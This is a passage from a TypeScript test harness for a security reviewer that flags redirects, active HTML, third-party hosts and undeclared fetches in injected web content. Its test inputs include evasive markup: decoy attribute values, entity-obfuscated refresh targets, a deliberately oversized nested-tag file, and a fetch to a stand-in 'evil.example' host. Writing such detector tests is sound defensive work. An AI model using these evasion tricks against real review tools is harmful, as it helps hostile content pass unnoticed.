  check('a refresh with only a number is still a finding, with no host', (() => { const r = refresh(`<meta http-equiv="refresh" content="30">`); return hasId(r, 'meta-refresh') && r.summary.hosts.thirdParty.length === 0 && !/could not be read/.test(r.findings.find((f) => f.id === 'meta-refresh')?.message ?? ''); })());
  check('a refresh whose target can not be read says so', /could not be read/.test(refresh(`<meta http-equiv="refresh" content="0;url=https://a b.example/x">`).findings.find((f) => f.id === 'meta-refresh')?.message ?? ''));
  check('a refresh with no content or with character references is flagged as unreadable, never skipped', ['<meta http-equiv="refresh">', '<meta http-equiv="refresh" content="0;url=https&bogus;//cdn.example/">'].every((m) => /could not be read/.test(refresh(m).findings.find((f) => f.id === 'meta-refresh')?.message ?? '')));
  // One scan, no substring search: an attribute name inside another attribute's value is not an attribute.
  check('http-equiv and content named inside another attribute\'s value are not attributes', (() => { const r = refresh(`<meta data-x="http-equiv=refresh content=0;url=https://decoy.example/" name="x">`); return !hasId(r, 'meta-refresh') && !r.summary.hosts.thirdParty.includes('decoy.example'); })());
  check('a decoy content inside a title value does not hide the real one', (() => { const r = refresh(`<meta title="content=0;url=https://decoy.example/" http-equiv="refresh" content="0;url=https://cdn.example/x">`); return hasId(r, 'meta-refresh') && r.summary.hosts.thirdParty.includes('cdn.example') && !r.summary.hosts.thirdParty.includes('decoy.example'); })());
  check('a duplicate content is a finding and both values are judged', (() => { const r = refresh(`<meta http-equiv=refresh content="0;url=/safe" content="0;url=https://cdn.example/x">`); return hasId(r, 'markup-duplicate-attribute') && hasId(r, 'meta-refresh') && r.summary.hosts.thirdParty.includes('cdn.example'); })());
  check('a duplicate http-equiv is a finding, and a refresh among them is flagged', (() => { const r = refresh(`<meta http-equiv="content-type" http-equiv="refresh" content="0;url=https://cdn.example/x">`); return hasId(r, 'markup-duplicate-attribute') && hasId(r, 'meta-refresh') && r.summary.hosts.thirdParty.includes('cdn.example'); })());
  check('upper-case tag and attribute names are read', (() => { const r = refresh(`<META HTTP-EQUIV="Refresh" CONTENT="0;URL=https://cdn.example/x">`); return hasId(r, 'meta-refresh') && r.summary.hosts.thirdParty.includes('cdn.example'); })());
  check('an unterminated meta tag is flagged and says the markup could not be read in full', (() => { const r = refresh(`<meta http-equiv="refresh" content="0;url=https://cdn.example/x`); return hasId(r, 'meta-refresh') && hasId(r, 'review-limit-exceeded'); })());
  check('an unterminated comment is unreadable, never skipped', hasId(refresh(`<!-- <meta http-equiv="refresh" content="0;url=https://cdn.example/x">`), 'review-limit-exceeded'));
  check('a duplicated src is a finding and both addresses are judged', (() => { const r = refresh(`<img src="/ok.png" src="https://cdn.example/x.png">`); return hasId(r, 'markup-duplicate-attribute') && r.summary.hosts.thirdParty.includes('cdn.example'); })());
  check('an element after a stray quote in an unquoted value is still read (the tokenizer follows the HTML states)', (() => { const r = refresh(`<a title=x"><meta http-equiv="refresh" content="0;url=https://cdn.example/x">">`); return hasId(r, 'meta-refresh') && r.summary.hosts.thirdParty.includes('cdn.example'); })());
  check('an attribute value with a reference the decoder does not know is unreadable, never trusted', (() => { const r = refresh(`<img src="https&bogus;//cdn.example/x.png">`); return hasId(r, 'html-injection-active') && hasId(r, 'review-limit-exceeded'); })());
  check('markup the scan could not read sets the active finding, so every caller raises it', hasId(refresh(`<p class="x`), 'html-injection-active') && hasId(review(`function m(el) { el.innerHTML = '<p class="x'; }`), 'html-injection-active'));
  // Nested raw-text openers: their bodies end at the same closer, and are handed to a consumer once.
  {
    const pad = (n: number): string => 'b{color:red}'.repeat(Math.ceil(n / 12));
    const nestedStyle = `<style>a{background:url(https://cdn.example/x.png)}${'<style>'.repeat(1990)}${pad(40000)}</style>`;
    const nestedScript = `<script>fetch('https://cdn.example/s');${'<script>'.repeat(1990)}${pad(40000)}</script>`;
    check(`the hostile file is about 64 KiB (${nestedStyle.length} characters)`, nestedStyle.length > 50000 && nestedStyle.length <= 65536);
    const timedReview = (label: string, run: () => ReviewReport): ReviewReport => {
      const begin = Date.now();
      const r = run();
      const ms = Date.now() - begin;
      check(`${label} finishes in time (${ms} ms)`, ms < 2500, String(ms));
      return r;
    };
    const rc = timedReview('2,000 nested <style> openers in a composition', () => reviewFile(html(nestedStyle)));
    check('the host named inside the outer style body is still reported', rc.summary.hosts.thirdParty.includes('cdn.example') && hasId(rc, 'css-resource-reference') && !hasId(rc, 'review-limit-exceeded'));
    const ri = timedReview('2,000 nested <style> openers in inject-html (reviewShimParts)', () => reviewShimParts({ name: 'n', spec: { id: 's', version: 1, match: { hosts: ['a.example'] }, rules: [{ id: 'r', anchor: { primary: { kind: 'css', value: 'body' } }, mutations: [{ kind: 'inject-html', html: nestedStyle }] }] } }));
    check('and in inject-html', ri.summary.hosts.thirdParty.includes('cdn.example'));
    const rs = timedReview('2,000 nested <script> openers in a composition', () => reviewFile(html(nestedScript)));
    check('the outer script body is reviewed as code (its fetch names the host), once', rs.summary.hosts.thirdParty.includes('cdn.example') && !hasId(rs, 'review-limit-exceeded'));
    check('a style that is NOT nested is still handed out separately', (() => { const r = reviewFile(html(`<style>a{background:url(https://one.example/x.png)}</style><style>b{background:url(https://two.example/y.png)}</style>`)); return r.summary.hosts.thirdParty.includes('one.example') && r.summary.hosts.thirdParty.includes('two.example'); })());
  }
  check('an http-equiv spelled with character references is still a refresh', hasId(refresh(`<meta http-equiv="&#114;efresh" content="0;url=/x">`), 'meta-refresh'));
  check('a meta that is not a refresh is not flagged', !hasId(refresh(`<meta http-equiv="content-type" content="text/html"><meta name="viewport" content="width=device-width">`), 'meta-refresh'));
  check('a refresh in markup a handler writes is flagged too', hasId(review(`function m() { document.body.innerHTML = '<meta http-equiv="refresh" content="0;url=https://cdn.example/">'; }`), 'meta-refresh'));
  // Every cap that drops input says so, and every style source is checked.
  check('styles past the markup cap raise the limit finding', hasId(reviewFile(html(`${'<p></p>'.repeat(12000)}<style>a{background:url(https://late.example/x.png)}</style>`)), 'review-limit-exceeded'));
  check('more style sources than the scan reads raise the limit finding', hasId(reviewFile(html(`${'<p style="color:red"></p>'.repeat(2500)}`)), 'review-limit-exceeded'));
  check('every style source is checked, not only the first with a reach', (() => {
    const r = reviewFile(html(`<style>a{background:url(https://one.example/x.png)}</style><style>@import "https://two.example/s.css";</style>`));
    return r.findings.filter((f) => f.id === 'css-resource-reference').length >= 2;
  })());
  check('composition HTML iframe, object, embed and an inline handler are flagged as active', ['<iframe src="/f"></iframe>', '<object data="/o"></object>', '<embed src="/e">', '<p onclick="x()">a</p>'].every((m) => hasId(reviewFile(html(m)), 'html-injection-active')));
  check('an attribute value ends at its closing quote', compThird(html(`<img src="https://cdn.example" alt="x y">`)).includes('cdn.example'));
  // First-party is core's own host matcher (`hostMatches`, the rule `match.hosts` uses) given the host and the port the
  // product would parse: empty for the scheme's default, so `https://h:443/` is `h`.
  const scopeOf = (url: string, pattern: string): 'first' | 'third' | 'none' => {
    const r = review(`function m() { fetch('${url}'); }`, { hosts: [pattern] });
    const all = (list: string[]): boolean => list.some((h) => h === 'h.example' || h.startsWith('h.example:') || h.startsWith('[2001:db8::1]'));
    return all(r.summary.hosts.firstParty) ? 'first' : all(r.summary.hosts.thirdParty) ? 'third' : 'none';
  };
  check('https://h:443/ is `h` to the product: a pattern h:443 does not match it, h does', scopeOf('https://h.example:443/', 'h.example:443') === 'third' && scopeOf('https://h.example:443/', 'h.example') === 'first');
  check('http://h:80/ likewise', scopeOf('http://h.example:80/', 'h.example:80') === 'third' && scopeOf('http://h.example:80/', 'h.example') === 'first');
  check('https://h:8443/ matches h:8443 and not h:443', scopeOf('https://h.example:8443/', 'h.example:8443') === 'first' && scopeOf('https://h.example:8443/', 'h.example:443') === 'third');
  check('http://h:443/ is a non-default port for http: it matches h:443', scopeOf('http://h.example:443/', 'h.example:443') === 'first');
  check('https://h:80/ is a non-default port for https: it matches h:80', scopeOf('https://h.example:80/', 'h.example:80') === 'first');
  check('a scheme-relative //h:443/ has no known scheme: a pattern with that port is not matched, a pattern without a port is', scopeOf('//h.example:443/x', 'h.example:443') === 'third' && scopeOf('//h.example:443/x', 'h.example') === 'first');
  check('a scheme-relative //h:8443/ is as written', scopeOf('//h.example:8443/x', 'h.example:8443') === 'first' && scopeOf('//h.example:8443/x', 'h.example:443') === 'third');
  check('an IPv6 literal follows the same rule with its port', (() => {
    const r1 = review(`function m() { fetch('https://[2001:db8::1]:443/x'); }`, { hosts: ['[2001:db8::1]:443'] });
    const r2 = review(`function m() { fetch('https://[2001:db8::1]:8443/x'); }`, { hosts: ['[2001:db8::1]:8443'] });
    return r1.summary.hosts.thirdParty.includes('[2001:db8::1]') && r2.summary.hosts.firstParty.includes('[2001:db8::1]:8443');
  })());
  check('the port as written is evidence only: the host in the summary is the product\'s', hostsOf(`function m() { fetch('https://a.example:443/x'); }`).includes('a.example') && !hostsOf(`function m() { fetch('https://a.example:443/x'); }`).includes('a.example:443'));
  check('a fetch declaration ignores the port, as the broker does: https://a.example:8443 is covered by fetch:a.example', (() => { const r = review(`function m({ api }) { api.fetch('https://a.example:8443/x'); }`, { permissions: ['fetch:a.example'] }); return hasId(r, 'declared-reach') && !hasId(r, 'undeclared-reach'); })());
  check('first-party matching with a port: a pattern with a port covers exactly that port', (() => { const r = review(`function m() { fetch('https://a.example:8443/x'); fetch('https://a.example:9000/y'); }`, { hosts: ['a.example:8443'] }); return r.summary.hosts.firstParty.includes('a.example:8443') && r.summary.hosts.thirdParty.includes('a.example:9000'); })());
  // [1] composition window.api.fetch(host, path, options)
  const compFetch = (js: string): ReviewReport => reviewFile({ format: 'shim/composition-1', name: 'c', manifest: { format: 'composition/1', name: 'c', entry: 'i.html', hosts: [{ host: 'api.example.org', endpoints: [{ method: 'GET', path: '/a', access: 'read' }] }] }, files: [{ path: 'a.js', contentType: 'text/javascript', contentBase64: Buffer.from(js).toString('base64') }] });
  check('composition api.fetch to a declared host is declared reach and not judged by the shim rules', (() => { const r = compFetch(`window.api.fetch('api.example.org', '/a', { method: 'GET' });`); return hasId(r, 'declared-reach') && !hasId(r, 'undeclared-reach') && !hasId(r, 'api-fetch-refused') && !hasId(r, 'non-canonical-host') && !hasId(r, 'placed-secret-unchecked'); })());
  check('composition api.fetch to an undeclared host is flagged', hasId(compFetch(`window.api.fetch('evil.example', '/a');`), 'undeclared-reach'));
  check('composition api.fetch with a computed host is a dynamic destination', hasId(compFetch(`window.api.fetch(h, '/a');`), 'api-fetch-dynamic-destination'));
  check('a composition host argument cut at the lexer limit is computed, not a host', hasId(compFetch(`window.api.fetch('api.example.org${long}', '/a');`), 'api-fetch-dynamic-destination'));
  check('composition api.fetch is compared to the manifest exactly (case counts)', hasId(compFetch(`window.api.fetch('API.example.org', '/a');`), 'undeclared-reach'));
  check('a script also using page fetch is described as a page fetch in the file', (() => { const r = compFetch(`window.api.fetch('api.example.org', '/a'); fetch('https://api.example.org/b');`); const f = r.findings.find((x) => /page/.test(x.message)); return f !== undefined && !/CSP|connect-src/.test(f.message); })());
}

if (failures > 0) {
  console.error(`\nreview-harness: ${failures} failed`);
  process.exit(1);
}
console.log('\nreview-harness: all checks passed');
